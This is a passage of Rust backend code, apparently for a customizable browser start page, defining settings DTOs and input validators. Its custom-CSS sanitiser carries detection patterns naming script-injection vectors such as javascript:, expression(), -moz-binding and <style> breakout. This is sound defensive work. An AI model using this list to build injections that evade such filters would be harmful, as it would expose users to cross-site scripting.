use std::sync::OnceLock;

use axum::Json;
use regex::Regex;
use serde::{Deserialize, Deserializer, Serialize};
use url::Url;

use super::entities::{
    BackupRecord, DirectoryLinkRow, UserRow, WallpaperFavoriteRow, WallpaperRow,
};

// ============================================================================
// 1. Standard API Response Envelope & Health DTO
// ============================================================================

#[derive(Debug, Serialize)]
pub struct ApiResponse<T: Serialize> {
    pub code: i32,
    pub data: T,
    pub message: &'static str,
}

impl<T: Serialize> ApiResponse<T> {
    pub fn ok(data: T) -> Json<Self> {
        Json(Self {
            code: 0,
            data,
            message: "ok",
        })
    }
}

#[derive(Debug, Serialize)]
pub struct HealthData {
    pub status: &'static str,
    pub version: &'static str,
    pub time: String,
}

// ============================================================================
// 2. Auth & User DTOs
// ============================================================================

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UserProfile {
    pub id: String,
    pub username: String,
    pub email: Option<String>,
    pub nickname: String,
    pub avatar: Option<String>,
    pub created_at: String,
}

impl From<UserRow> for UserProfile {
    fn from(row: UserRow) -> Self {
        Self {
            id: row.id,
            username: row.username,
            email: row.email,
            nickname: row.nickname,
            avatar: row.avatar,
            created_at: row.created_at,
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct RegisterRequest {
    pub username: String,
    #[serde(default)]
    pub email: Option<String>,
    pub password: String,
    #[serde(default)]
    pub nickname: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct LoginRequest {
    pub account: String,
    pub password: String,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AuthResponse {
    pub token: String,
    pub user: UserProfile,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LogoutResponse {
    pub logged_out: bool,
}

fn deserialize_double_option<'de, T, D>(deserializer: D) -> Result<Option<Option<T>>, D::Error>
where
    T: Deserialize<'de>,
    D: Deserializer<'de>,
{
    Option::<T>::deserialize(deserializer).map(Some)
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UpdateProfileRequest {
    #[serde(default)]
    pub nickname: Option<String>,
    #[serde(default, deserialize_with = "deserialize_double_option")]
    pub email: Option<Option<String>>,
    #[serde(default, deserialize_with = "deserialize_double_option")]
    pub avatar: Option<Option<String>>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct UpdatePasswordRequest {
    pub current_password: String,
    pub new_password: String,
}

#[derive(Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct UpdatedResponse {
    pub updated: bool,
}

// ============================================================================
// 3. Desktop Layout, Settings & Widget Data DTOs
// ============================================================================

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DesktopItem {
    pub id: String,
    #[serde(rename = "type")]
    pub item_type: String,
    pub name: String,
    #[serde(default = "default_item_size")]
    pub size: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon_text: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bg_color: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub description: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub children: Option<Vec<DesktopItem>>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub widget_type: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub config: Option<serde_json::Value>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub shell: Option<serde_json::Value>,
}

fn default_item_size() -> String {
    "1x1".to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DesktopPage {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub items: Vec<DesktopItem>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pinned: Option<bool>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DockItem {
    pub id: String,
    #[serde(rename = "type")]
    pub item_type: String,
    pub name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon_text: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bg_color: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SearchEngine {
    pub id: String,
    pub name: String,
    pub url: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default = "default_true")]
    pub enabled: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub default_active: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub is_custom: Option<bool>,
}

fn default_true() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct OpenModeSettings {
    pub icon_open_in_new_tab: bool,
    pub search_open_in_new_tab: bool,
}

impl Default for OpenModeSettings {
    fn default() -> Self {
        Self {
            icon_open_in_new_tab: true,
            search_open_in_new_tab: true,
        }
    }
}

fn deserialize_lenient_u32<'de, D>(deserializer: D) -> Result<u32, D::Error>
where
    D: Deserializer<'de>,
{
    struct LenientU32Visitor;
    impl<'de> serde::de::Visitor<'de> for LenientU32Visitor {
        type Value = u32;

        fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
            f.write_str("a non-negative number")
        }

        fn visit_u64<E: serde::de::Error>(self, v: u64) -> Result<u32, E> {
            Ok(v.min(u32::MAX as u64) as u32)
        }

        fn visit_i64<E: serde::de::Error>(self, v: i64) -> Result<u32, E> {
            Ok(v.max(0).min(u32::MAX as i64) as u32)
        }

        fn visit_f64<E: serde::de::Error>(self, v: f64) -> Result<u32, E> {
            if !v.is_finite() || v <= 0.0 {
                Ok(0)
            } else {
                Ok(v.round().min(u32::MAX as f64) as u32)
            }
        }
    }

    deserializer.deserialize_any(LenientU32Visitor)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SearchBarSettings {
    pub visible: bool,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub height: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub border_radius: u32,
    pub opacity: f64,
    pub show_history: bool,
    pub show_suggestions: bool,
    pub enable_translate: bool,
    pub auto_clear_input: bool,
    pub placeholder: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub preferred_translate_engine: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub local_search_first: Option<bool>,
}

impl Default for SearchBarSettings {
    fn default() -> Self {
        Self {
            visible: true,
            height: 46,
            border_radius: 23,
            opacity: 0.85,
            show_history: true,
            show_suggestions: true,
            enable_translate: true,
            auto_clear_input: false,
            placeholder: "输入搜索内容...".to_string(),
            preferred_translate_engine: None,
            local_search_first: None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DockSettings {
    pub visible: bool,
    pub auto_hide: bool,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub icon_size: u32,
    pub opacity: f64,
    pub show_divider: bool,
    pub show_labels: bool,
}

impl Default for DockSettings {
    fn default() -> Self {
        Self {
            visible: true,
            auto_hide: false,
            icon_size: 48,
            opacity: 0.72,
            show_divider: true,
            show_labels: true,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct IconSettings {
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub size: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub border_radius: u32,
    pub opacity: f64,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub gap_x: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub gap_y: u32,
    pub show_name: bool,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub name_font_size: u32,
    pub name_color: String,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub max_width: u32,
}

impl Default for IconSettings {
    fn default() -> Self {
        Self {
            size: 64,
            border_radius: 16,
            opacity: 1.0,
            gap_x: 24,
            gap_y: 22,
            show_name: true,
            name_font_size: 12,
            name_color: "#ffffff".to_string(),
            max_width: 1200,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ClockSettings {
    pub visible: bool,
    pub format24h: bool,
    pub show_seconds: bool,
    pub show_date: bool,
    pub show_weekday: bool,
    pub show_lunar: bool,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub font_size: u32,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub font_weight: u32,
    pub color: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub show_greeting: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub greeting_name: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub show_natural_weather: Option<bool>,
}

impl Default for ClockSettings {
    fn default() -> Self {
        Self {
            visible: true,
            format24h: true,
            show_seconds: false,
            show_date: true,
            show_weekday: true,
            show_lunar: true,
            font_size: 56,
            font_weight: 500,
            color: "#ffffff".to_string(),
            show_greeting: None,
            greeting_name: None,
            show_natural_weather: None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WallpaperSettings {
    #[serde(rename = "type")]
    pub wallpaper_type: String,
    pub value: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub thumbnail: Option<String>,
    #[serde(deserialize_with = "deserialize_lenient_u32")]
    pub blur: u32,
    pub mask_opacity: f64,
    pub auto_rotate_bing: bool,
}

impl Default for WallpaperSettings {
    fn default() -> Self {
        Self {
            wallpaper_type: "gradient".to_string(),
            value: "linear-gradient(135deg, #1e3c72 0%, #2a5298 50%, #6b7db3 100%)".to_string(),
            thumbnail: None,
            blur: 0,
            mask_opacity: 0.15,
            auto_rotate_bing: false,
        }
    }
}

pub const MAX_CUSTOM_CSS_BYTES: usize = 64 * 1024;
pub const MAX_CUSTOM_CSS_CHARS: usize = MAX_CUSTOM_CSS_BYTES;
pub const MAX_DESKTOP_PAGES: usize = 50;
pub const MAX_ITEMS_PER_CONTAINER: usize = 5_000;
pub const MAX_TOTAL_DESKTOP_ITEMS: usize = 10_000;
pub const MAX_DOCK_ITEMS: usize = 200;
pub const MAX_SEARCH_ENGINES: usize = 200;
pub const MAX_SEARCH_HISTORY_ITEMS: usize = 500;
pub const MAX_FAVORITE_WALLPAPERS: usize = 1_000;
pub const MAX_TODOS: usize = 2_000;
pub const MAX_NOTES: usize = 1_000;
pub const MAX_POMODORO_HISTORY_DAYS: usize = 5_000;
pub const MAX_JSON_VALUE_DEPTH: usize = 16;
const MAX_FOLDER_NESTING_DEPTH: usize = 8;

/// Check whether `raw` is a valid frontend IndexedDB asset handle (`idb://wp-...` or `idb://icon-...`).
pub fn is_safe_idb_asset_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    let rest = trimmed
        .strip_prefix("idb://wp-")
        .or_else(|| trimmed.strip_prefix("idb://icon-"));
    match rest {
        Some(token) => {
            (6..=64).contains(&token.len())
                && token
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        }
        None => false,
    }
}

/// Check whether `raw` is a safe same-origin relative asset path (`/uploads/...` or `/api/...`).
pub fn is_safe_relative_asset_path(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.chars().any(|c| c.is_control()) {
        return false;
    }
    (trimmed.starts_with("/uploads/") || trimmed.starts_with("/api/"))
        && !trimmed.starts_with("//")
        && !trimmed.contains("..")
        && !trimmed.contains('\\')
}

/// Check whether `raw` is a safe raster `data:image/(png|jpeg|jpg|webp|gif|ico|x-icon);base64,...` URI.
/// Explicitly rejects `data:image/svg+xml`, `data:text/html`, and any non-raster media type.
pub fn is_safe_raster_data_image_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.len() > 2 * 1024 * 1024
        || trimmed.chars().any(|c| c.is_control())
    {
        return false;
    }

    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    let Some((header, payload)) = compact.split_once(',') else {
        return false;
    };
    if payload.is_empty()
        || !payload
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '='))
    {
        return false;
    }

    matches!(
        header.to_ascii_lowercase().as_str(),
        "data:image/png;base64"
            | "data:image/jpeg;base64"
            | "data:image/jpg;base64"
            | "data:image/webp;base64"
            | "data:image/gif;base64"
            | "data:image/ico;base64"
            | "data:image/x-icon;base64"
            | "data:image/vnd.microsoft.icon;base64"
    )
}

/// Check whether `raw` is a safe `http://` or `https://` URL (supporting `{query}` search templates).
pub fn is_safe_http_or_https_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.chars().any(|c| c.is_control()) {
        return false;
    }

    let lower = trimmed.to_ascii_lowercase();
    if !lower.starts_with("http://") && !lower.starts_with("https://") {
        return false;
    }

    let candidate = trimmed.replace("{query}", "q").replace(' ', "%20");
    match Url::parse(&candidate) {
        Ok(parsed) => {
            matches!(parsed.scheme(), "http" | "https")
                && parsed.host_str().is_some_and(|h| !h.is_empty())
        }
        Err(_) => false,
    }
}

/// Check whether `raw` is a safe CSS hex color, functional color (`rgb`/`hsl`/`oklch`),
/// safe CSS color/theme keyword, or CSS gradient (`linear-gradient`, `radial-gradient`, `conic-gradient`)
/// free of `url()` or escapes.
pub fn is_safe_css_color_or_gradient(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 2048 || trimmed.chars().any(|c| c.is_control()) {
        return false;
    }

    if let Some(hex) = trimmed.strip_prefix('#') {
        return matches!(hex.len(), 3 | 4 | 6 | 8) && hex.chars().all(|c| c.is_ascii_hexdigit());
    }

    let lower = trimmed.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "transparent"
            | "currentcolor"
            | "inherit"
            | "initial"
            | "unset"
            | "white"
            | "black"
            | "red"
            | "green"
            | "blue"
            | "yellow"
            | "orange"
            | "purple"
            | "pink"
            | "gray"
            | "grey"
            | "cyan"
            | "teal"
            | "indigo"
            | "violet"
            | "amber"
            | "sky"
            | "emerald"
            | "rose"
            | "slate"
    ) {
        return true;
    }

    let allowed_fn = [
        "rgb(",
        "rgba(",
        "hsl(",
        "hsla(",
        "oklch(",
        "oklab(",
        "linear-gradient(",
        "radial-gradient(",
        "conic-gradient(",
        "repeating-linear-gradient(",
        "repeating-radial-gradient(",
        "repeating-conic-gradient(",
    ]
    .iter()
    .any(|prefix| lower.starts_with(prefix));

    if !allowed_fn || !lower.ends_with(')') {
        return false;
    }

    if lower.contains("url(")
        || lower.contains("image-set(")
        || lower.contains("expression(")
        || lower.contains("import")
    {
        return false;
    }

    let mut depth: i32 = 0;
    for ch in trimmed.chars() {
        if !(ch.is_ascii_alphanumeric()
            || matches!(
                ch,
                ' ' | '#' | '%' | '.' | ',' | '(' | ')' | '+' | '-' | '/'
            ))
        {
            return false;
        }
        if ch == '(' {
            depth += 1;
        } else if ch == ')' {
            depth -= 1;
            if depth < 0 {
                return false;
            }
        }
    }

    depth == 0
}

/// Validate external link or custom font URLs (`http://`, `https://`, or `/uploads/`).
pub fn validate_safe_link_or_font_url(raw: &str, field_label: &str) -> Result<(), String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(());
    }
    if trimmed.len() > 2048 {
        return Err(format!("{field_label}长度不能超过 2048 个字符"));
    }
    if is_safe_http_or_https_url(trimmed) || is_safe_relative_asset_path(trimmed) {
        Ok(())
    } else {
        Err(format!(
            "{field_label}包含不安全的 URL 协议，仅支持 http://、https:// 或 /uploads/ 站内路径"
        ))
    }
}

/// Validate icon values (`http://`, `https://`, `/uploads/`, `idb://icon-...`, safe raster `data:image/...`, or plain icon slug).
pub fn validate_safe_icon_value(raw: &str, field_label: &str) -> Result<(), String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(());
    }
    if is_safe_http_or_https_url(trimmed)
        || is_safe_relative_asset_path(trimmed)
        || is_safe_idb_asset_url(trimmed)
        || is_safe_raster_data_image_url(trimmed)
    {
        return Ok(());
    }

    // Allow short plain icon tokens/emojis without scheme separator or HTML/path metacharacters
    let is_plain_slug = trimmed.chars().count() <= 64
        && !trimmed.contains(':')
        && !trimmed.contains('/')
        && !trimmed.contains('\\')
        && !trimmed.contains('<')
        && !trimmed.contains('>')
        && !trimmed.chars().any(|c| c.is_control() || c.is_whitespace());

    if is_plain_slug {
        Ok(())
    } else {
        Err(format!(
            "{field_label}包含不安全的 URL 协议，拒绝 javascript:/data:image/svg+xml 等危险内容"
        ))
    }
}

/// Validate wallpaper `url`/`value`/`thumbnail` according to optional `wp_type` (`image`, `bing`, `solid`, `gradient`).
pub fn validate_safe_wallpaper_value(
    raw: &str,
    wp_type: Option<&str>,
    field_label: &str,
) -> Result<(), String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(format!("{field_label}不能为空"));
    }

    let is_safe_asset = is_safe_http_or_https_url(trimmed)
        || is_safe_relative_asset_path(trimmed)
        || is_safe_idb_asset_url(trimmed)
        || is_safe_raster_data_image_url(trimmed);

    match wp_type {
        Some("image" | "bing") => {
            if is_safe_asset {
                Ok(())
            } else {
                Err(format!(
                    "{field_label}包含不安全的 URL 协议，仅支持 http://、https://、/uploads/ 或安全光栅图片"
                ))
            }
        }
        _ => {
            if is_safe_asset || is_safe_css_color_or_gradient(trimmed) {
                Ok(())
            } else {
                Err(format!(
                    "{field_label}包含不安全的协议或样式，仅支持 http://、https://、/uploads/、安全光栅图片或纯色/渐变"
                ))
            }
        }
    }
}

pub fn validate_optional_css_color(raw: &str, field_label: &str) -> Result<(), String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Ok(());
    }
    if is_safe_css_color_or_gradient(trimmed) {
        Ok(())
    } else {
        Err(format!("{field_label}包含不安全的颜色或渐变格式"))
    }
}

pub fn validate_unit_ratio(val: f64, field_label: &str) -> Result<(), String> {
    if !val.is_finite() || !(0.0..=1.0).contains(&val) {
        return Err(format!("{field_label}必须在 0.0 到 1.0 范围内"));
    }
    Ok(())
}

/// Iteratively verify that a `serde_json::Value` tree does not exceed `max_depth` nested containers.
pub fn validate_json_value_depth(
    root: &serde_json::Value,
    max_depth: usize,
    field_label: &str,
) -> Result<(), String> {
    let mut stack: Vec<(&serde_json::Value, usize)> = vec![(root, 0)];
    while let Some((node, depth)) = stack.pop() {
        match node {
            serde_json::Value::Array(items) => {
                let next_depth = depth + 1;
                if next_depth > max_depth {
                    return Err(format!(
                        "{field_label} JSON 嵌套层级不能超过 {max_depth} 层"
                    ));
                }
                for child in items {
                    stack.push((child, next_depth));
                }
            }
            serde_json::Value::Object(map) => {
                let next_depth = depth + 1;
                if next_depth > max_depth {
                    return Err(format!(
                        "{field_label} JSON 嵌套层级不能超过 {max_depth} 层"
                    ));
                }
                for child in map.values() {
                    stack.push((child, next_depth));
                }
            }
            _ => {}
        }
    }
    Ok(())
}

pub fn is_safe_blob_asset_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.len() <= 5
        || trimmed.len() > 2048
        || !trimmed[..5].eq_ignore_ascii_case("blob:")
        || trimmed.contains("..")
        || trimmed.contains('\\')
        || trimmed.chars().any(|c| c.is_control() || c.is_whitespace())
    {
        return false;
    }
    match Url::parse(&trimmed[5..]) {
        Ok(inner) => match inner.scheme() {
            // Only allow loopback dev origins or browser extension origins; disallow third-party `blob:https://...`
            "http" => inner
                .host_str()
                .is_some_and(crate::config::is_loopback_host),
            "chrome-extension" | "moz-extension" => inner
                .host_str()
                .is_some_and(crate::is_valid_extension_id_token),
            _ => false,
        },
        Err(_) => false,
    }
}

/// Check whether `raw` is an allowed asset URL inside user `custom_css` (`url(...)` / `image-set(...)`).
/// Only permits `/uploads/...` (excluding `/api/`), `idb://...`, `blob:...`, and safe raster `data:image/...;base64,...`.
pub fn is_safe_custom_css_asset_url(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty()
        || trimmed.chars().any(|c| c.is_control())
        || trimmed.contains('"')
        || trimmed.contains('\'')
        || trimmed.contains('(')
        || trimmed.contains(')')
    {
        return false;
    }

    if trimmed.starts_with("/uploads/") {
        return !trimmed.starts_with("//")
            && !trimmed.contains("..")
            && !trimmed.contains('\\')
            && !trimmed.chars().any(char::is_whitespace);
    }

    is_safe_idb_asset_url(trimmed)
        || is_safe_blob_asset_url(trimmed)
        || is_safe_raster_data_image_url(trimmed)
}

fn is_illegal_css_control_char(ch: char) -> bool {
    let code = ch as u32;
    code <= 0x08 || code == 0x0B || code == 0x0C || (0x0E..=0x1F).contains(&code) || code == 0x7F
}

fn is_css_newline(ch: char) -> bool {
    matches!(ch, '\n' | '\r' | '\x0C')
}

fn is_css_whitespace(ch: char) -> bool {
    matches!(ch, ' ' | '\t' | '\n' | '\r' | '\x0C')
}

fn decode_css_hex_escape(chars: &[char], hex_start: usize) -> Result<(char, usize), String> {
    let len = chars.len();
    let mut end = hex_start;
    while end < len && end - hex_start < 6 && chars[end].is_ascii_hexdigit() {
        end += 1;
    }
    let hex_str: String = chars[hex_start..end].iter().collect();
    let cp = u32::from_str_radix(&hex_str, 16)
        .map_err(|_| "自定义 CSS 包含无效的十六进制转义".to_string())?;

    if cp == 0 || cp > 0x10FFFF || (0xD800..=0xDFFF).contains(&cp) || cp <= 0x1F || cp == 0x7F {
        return Err("自定义 CSS 包含非法的十六进制控制字符转义".to_string());
    }
    let decoded =
        char::from_u32(cp).ok_or_else(|| "自定义 CSS 包含无效的 Unicode 转义码位".to_string())?;

    if end < len && is_css_whitespace(chars[end]) {
        if chars[end] == '\r' && end + 1 < len && chars[end + 1] == '\n' {
            end += 2;
        } else {
            end += 1;
        }
    }

    Ok((decoded, end))
}

/// Strip CSS comments and normalize CSS Syntax Level 3 hex/backslash escapes outside & inside quoted strings.
fn normalize_css_for_security_scan(css: &str) -> Result<String, String> {
    let chars: Vec<char> = css.chars().collect();
    let len = chars.len();
    let mut out = String::with_capacity(css.len());
    let mut i = 0usize;

    while i < len {
        let ch = chars[i];

        // 1. Strip block comments `/* ... */` outside strings (defeats `u/**/rl(...)` & `@/**/import`)
        if ch == '/' && i + 1 < len && chars[i + 1] == '*' {
            i += 2;
            while i + 1 < len && !(chars[i] == '*' && chars[i + 1] == '/') {
                i += 1;
            }
            if i + 1 < len {
                i += 2;
            } else {
                break;
            }
            continue;
        }

        // 2. Quoted strings ("..." or '...') -> normalize to double-quoted string with escapes decoded
        if ch == '"' || ch == '\'' {
            let quote = ch;
            i += 1;
            let mut decoded_str = String::new();
            let mut closed = false;

            while i < len {
                let sc = chars[i];
                if sc == quote {
                    closed = true;
                    i += 1;
                    break;
                }
                if is_css_newline(sc) {
                    return Err("自定义 CSS 包含未闭合的跨行字符串引号".to_string());
                }
                if sc == '\\' {
                    if i + 1 >= len {
                        return Err("自定义 CSS 字符串末尾包含悬空反斜杠".to_string());
                    }
                    let next = chars[i + 1];
                    if is_css_newline(next) {
                        i += if next == '\r' && i + 2 < len && chars[i + 2] == '\n' {
                            3
                        } else {
                            2
                        };
                        continue;
                    }
                    if next.is_ascii_hexdigit() {
                        let (decoded_ch, next_idx) = decode_css_hex_escape(&chars, i + 1)?;
                        decoded_str.push(decoded_ch);
                        i = next_idx;
                        continue;
                    }
                    decoded_str.push(next);
                    i += 2;
                    continue;
                }
                decoded_str.push(sc);
                i += 1;
            }

            if !closed {
                return Err("自定义 CSS 包含未闭合的字符串引号".to_string());
            }

            out.push('"');
            for dc in decoded_str.chars() {
                if dc == '\\' || dc == '"' {
                    out.push('\\');
                }
                out.push(dc);
            }
            out.push('"');
            continue;
        }

        // 3. Backslash escapes outside strings
        if ch == '\\' {
            if i + 1 >= len {
                return Err("自定义 CSS 末尾包含悬空转义反斜杠".to_string());
            }
            let next = chars[i + 1];
            if is_css_newline(next) {
                out.push(' ');
                i += if next == '\r' && i + 2 < len && chars[i + 2] == '\n' {
                    3
                } else {
                    2
                };
                continue;
            }
            if next.is_ascii_hexdigit() {
                let (decoded_ch, next_idx) = decode_css_hex_escape(&chars, i + 1)?;
                out.push(decoded_ch);
                i = next_idx;
                continue;
            }
            if next.is_ascii_alphanumeric()
                || matches!(next, '_' | '-' | '@')
                || (next as u32) >= 0x80
            {
                out.push(next);
                i += 2;
                continue;
            }
            if matches!(
                next,
                ':' | '.' | '/' | '[' | ']' | '%' | '#' | '!' | '+' | '~' | '*'
            ) {
                out.push('\\');
                out.push(next);
                i += 2;
                continue;
            }
            return Err("自定义 CSS 包含不允许的语法分隔符转义".to_string());
        }

        out.push(ch);
        i += 1;
    }

    Ok(out)
}

fn find_matching_closing_paren(css: &str, content_start: usize) -> Option<usize> {
    let bytes = css.as_bytes();
    let len = bytes.len();
    let mut depth = 1usize;
    let mut i = content_start;

    while i < len {
        let b = bytes[i];
        if b == b'"' || b == b'\'' {
            let quote = b;
            i += 1;
            while i < len {
                if bytes[i] == b'\\' {
                    i += 2;
                    continue;
                }
                if bytes[i] == quote {
                    i += 1;
                    break;
                }
                i += 1;
            }
            continue;
        }
        if b == b'\\' {
            i += 2;
            continue;
        }
        if b == b'(' {
            depth += 1;
        } else if b == b')' {
            depth -= 1;
            if depth == 0 {
                return Some(i);
            }
        }
        i += 1;
    }
    None
}

fn unescape_normalized_css_quoted(inner: &str) -> String {
    let mut out = String::with_capacity(inner.len());
    let mut chars = inner.chars();
    while let Some(ch) = chars.next() {
        if ch == '\\' {
            if let Some(next) = chars.next() {
                out.push(next);
            }
        } else {
            out.push(ch);
        }
    }
    out
}

fn extract_css_url_argument(raw_arg: &str) -> Result<String, String> {
    let trimmed = raw_arg.trim();
    if trimmed.is_empty() {
        return Err("自定义 CSS url() 不能为空".to_string());
    }
    if (trimmed.starts_with('"') && trimmed.ends_with('"') && trimmed.len() >= 2)
        || (trimmed.starts_with('\'') && trimmed.ends_with('\'') && trimmed.len() >= 2)
    {
        Ok(unescape_normalized_css_quoted(
            &trimmed[1..trimmed.len() - 1],
        ))
    } else if trimmed
        .chars()
        .any(|c| matches!(c, '"' | '\'' | '(' | ')') || c.is_whitespace())
    {
        Err("自定义 CSS 未加引号的 url() 包含非法字符".to_string())
    } else {
        Ok(trimmed.to_string())
    }
}

fn css_style_breakout_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)<\s*/?\s*style\b|<!--|-->").expect("valid css style breakout regex")
    })
}

fn css_dangerous_at_rule_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)@\s*(?:import|charset|namespace)\b").expect("valid css at-rule regex")
    })
}

fn css_legacy_script_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:\bexpression\s*\(|-moz-binding\s*:|(?:^|[;{\s])behavior\s*:|javascript\s*:|vbscript\s*:)",
        )
        .expect("valid css legacy script regex")
    })
}

fn css_url_fn_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)url\s*\(").expect("valid css url() regex"))
}

fn css_image_set_fn_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)(?:-(?:webkit|moz|o|ms)-)?image-set\s*\(")
            .expect("valid css image-set() regex")
    })
}

fn css_type_fn_prefix_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"^(?i)type\s*\(\s*"([^"]*)"\s*\)"#).expect("valid css type() regex")
    })
}

fn css_valid_image_mime_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(?i)image/[a-z0-9.+-]+$").expect("valid image mime regex"))
}

/// Zero-trust server-side validator for `LayoutSettings.custom_css`, aligned with `frontend/src/utils/cssSafety.ts`.
pub fn validate_safe_custom_css(raw_css: &str) -> Result<(), String> {
    if raw_css.len() > MAX_CUSTOM_CSS_BYTES {
        return Err(format!(
            "自定义 CSS 大小不能超过 {} 字节（64KB）",
            MAX_CUSTOM_CSS_BYTES
        ));
    }

    if raw_css.chars().any(is_illegal_css_control_char) {
        return Err("自定义 CSS 包含非法控制字符".to_string());
    }

    if raw_css.trim().is_empty() {
        return Ok(());
    }

    if css_style_breakout_regex().is_match(raw_css) {
        return Err("自定义 CSS 严禁包含 <style> 标签或 HTML 注释闭合结构".to_string());
    }

    let normalized = normalize_css_for_security_scan(raw_css)?;
    if normalized.trim().is_empty() {
        return Ok(());
    }

    if css_style_breakout_regex().is_match(&normalized) {
        return Err("自定义 CSS 转义还原后包含非法的 <style> 标签突破内容".to_string());
    }

    if css_dangerous_at_rule_regex().is_match(&normalized) {
        return Err("自定义 CSS 禁止使用 @import、@charset 或 @namespace 规则".to_string());
    }

    if css_legacy_script_regex().is_match(&normalized) {
        return Err(
